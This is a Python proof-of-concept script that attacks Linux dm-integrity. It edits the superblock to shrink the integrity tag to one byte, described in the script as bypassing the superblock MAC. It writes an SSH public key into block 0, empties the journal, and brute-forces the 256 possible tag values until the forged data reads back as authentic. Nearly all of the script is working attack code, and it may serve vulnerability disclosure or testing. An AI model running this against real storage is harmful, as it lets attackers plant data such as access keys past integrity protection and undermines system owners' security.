#!/usr/bin/env python3
import os, struct, subprocess, sys
from pathlib import Path

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import dm_integrity as dmi

IMG      = Path(os.environ.get("IMG", "int.img"))
KEY      = Path(os.environ.get("KEY", "/tmp/integrity.key"))
NAME     = os.environ.get("NAME", "integrity0")
SIZE_MB  = int(os.environ.get("SIZE_MB", 100))
ALG      = os.environ.get("ALG", "hmac-sha256")
KEY_SIZE = int(os.environ.get("KEY_SIZE", 32))
PATCH_DATA = b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKg8qS08mdAhFcOlxaN0/YsD1kz7v/ABuzM4xn+eDwb8 bob@laptop"
PATCH_DATA_SIZE = len(PATCH_DATA)

SEP = "═" * 68


def sh(*cmd, **kw):
    return subprocess.run(cmd, check=True, **kw)


def wipe():
    if subprocess.run(["sudo", "dmsetup", "info", NAME],
                    capture_output=True).returncode == 0:
        sh("sudo", "integritysetup", "close", NAME)

    if IMG.exists():
        img_abs = str(IMG.resolve())
        out = subprocess.run(["losetup", "-j", img_abs],
                             capture_output=True, text=True).stdout
        for line in out.splitlines():
            sh("sudo", "losetup", "-d", line.split(":", 1)[0])
        IMG.unlink()


def init():
    print(f"→ creating {IMG} ({SIZE_MB} MiB)")
    with open(IMG, "wb") as f:
        f.truncate(SIZE_MB * 1024 * 1024)
    if not KEY.exists():
        print(f"→ generating {KEY} ({KEY_SIZE} bytes)")
        KEY.write_bytes(b"abcdefghijklmnopqrstuvwxyz123456"[:KEY_SIZE])
        KEY.chmod(0o600)
    print(f"→ integritysetup format ({ALG})")
    sh("sudo", "integritysetup", "format", str(IMG),
       "--integrity", ALG,
       "--integrity-key-file", str(KEY),
       "--integrity-key-size", str(KEY_SIZE),

       "--journal-integrity", ALG,
       "--journal-integrity-key-file", str(KEY),
       "--journal-integrity-key-size", str(KEY_SIZE),
       input=b"YES\n")


def edit_sb():
    blob = dmi.read_sb(IMG)
    blob[28] = 3
    struct.pack_into("<I", blob, 24, 0x18)
    struct.pack_into("<H", blob, 10, 1)
    with open(IMG, "r+b") as f:
        f.write(blob); f.flush(); os.fsync(f.fileno())


def patch_block_0(L):
    block_byte, _ = dmi.block_locations(L, 0)
    with open(IMG, "r+b") as f:
        f.seek(block_byte); f.write(PATCH_DATA)
        f.flush(); os.fsync(f.fileno())
    print(f"  patched block 0 data @ 0x{block_byte:x} with {PATCH_DATA}")


def section(title):
    print(); print(SEP); print(f" {title}"); print(SEP)

def display_sb():
    sb = dmi.read_sb(IMG)
    L = dmi.compute_layout(sb)
    flags = struct.unpack_from("<I", sb, 24)[0]
    sb_mac = bytes(sb[dmi.SECTOR_SIZE - 32:dmi.SECTOR_SIZE])
    print(f"  integrity_tag_size       = {L['tag_size']}")
    print(f"  block_size               = {L['block_size']}")
    print(f"  SB_FLAG_HAVE_JOURNAL_MAC = {'ON' if (flags & dmi.SB_FLAG_HAVE_JOURNAL_MAC) else 'OFF'}")
    print(f"  SB_FLAG_FIXED_HMAC       = {'ON' if (flags & dmi.SB_FLAG_FIXED_HMAC) else 'OFF'}")
    print(f"  sb_mac                   = {sb_mac.hex()}")

def main():
    sh("sudo", "true")

    section("1/4  wipe + init")
    wipe(); init()

    section("2/4  edit SB → log2_sectors_per_block=3, integrity_tag_size=1, bypassing superblock mac")

    print("Original SB:")
    display_sb()
    edit_sb()
    print("\nEdited SB:")
    display_sb()

    section("3/4  corrupt block 0 + neutralise journal")
    sb = dmi.read_sb(IMG)
    L = dmi.compute_layout(sb)
    patch_block_0(L)
    dmi.empty_journal(IMG, L)

    _, tag_off = dmi.block_locations(L, 0)

    section("4/4  brute-force tag 0 (1 byte → 256 candidates)")
    print(f"  target  : block 0 tag at byte 0x{tag_off:x} ({tag_off})")
    print(f"  method  : write candidate → integritysetup open → dd 4096 from /dev/mapper/{NAME}")
    print()

    loop = subprocess.check_output(
        ["sudo", "losetup", "-f", "--show", str(IMG.resolve())], text=True).strip()
    try:
        found = dmi.brute_force(IMG, loop, tag_off, NAME, ALG, KEY, KEY_SIZE)
        if found is None:
            sys.exit("✗ no tag value matched after 256 tries (unexpected)")
        print(f"  ✓ tag 0 = 0x{found:02x}")

        section(f"Result: first {PATCH_DATA_SIZE} bytes of /dev/mapper/{NAME}")
        out = subprocess.check_output(
            ["sudo", "dd", f"if=/dev/mapper/{NAME}",
             "bs=1", f"count={PATCH_DATA_SIZE}", "status=none"])
        print(f"  hex   : {out.hex()}")
        print(f"  ascii : " + "".join(chr(b) if 32 <= b < 127 else "." for b in out))
        sh("sudo", "integritysetup", "close", NAME)
    finally:
        subprocess.run(["sudo", "losetup", "-d", loop])

if __name__ == "__main__":
    main()
